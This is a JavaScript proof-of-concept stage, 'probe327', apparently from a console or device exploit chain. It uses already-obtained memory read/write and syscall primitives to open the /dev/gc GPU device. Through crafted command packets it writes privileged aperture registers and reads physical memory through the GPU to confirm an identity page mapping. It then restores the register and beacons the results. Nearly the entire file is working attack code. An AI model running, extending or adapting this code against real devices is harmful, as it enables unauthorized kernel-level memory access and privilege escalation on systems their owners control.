// probe327 — enable the system aperture through the working WRITE_DATA
// dst_sel=0 register write, then test identity on vmid0's page table.
// HIGH=0x66000 with 4 KiB units = ~1.7 GiB, covering PA 0x64de0000 while
// staying far below the ring VA 0xf800044000 (~1 TiB).
//   after write: 0x2986 readback, 0x2985 readback
//   TC read 0x64de0004 -> 0x00400000 means identity (PTE fill high word)
//   TC read 0x64de0000 -> 0
//   restore 0x2986=0
globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let w1 = -2, f1 = -2, c1 = -2, hi = 0, lo = 0, frA = -2, ptA = 0, frB = -2, ptB = 0, w2 = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(reg, ctrl) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl || 0);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000); // dst_sel=0 register | WR_CONFIRM
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    regwriteframe(0x2986, 0x00066000);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'wrHigh' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    copyframe(0x2986);
    const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyHi' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readHi' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
    copyframe(0x2985);
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyLo' });
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readLo' });
    calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return calls;
  }
  if (R === 3) {
    copyframe(0x64de0004, 0x00100002);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'tcA' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readA' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    copyframe(0x64de0000, 0x00100002);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'tcB' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readB' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  regwriteframe(0x2986, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'wrRestore' },
          { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
          { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); c1 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3])); return false; }
  if (R === 2) { hi = Number((u64(ro) >> 8n) & 0xffffffffn); lo = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { frA = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptA = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 4) { frB = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptB = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P327', `fd=${fd}|wr=${w1},${f1},${c1}|hi=${h(hi)}|lo=${h(lo)}|tcA=${frA}/${h(ptA)}|tcB=${frB}/${h(ptB)}|restore=${w2}|e${e}`);
}
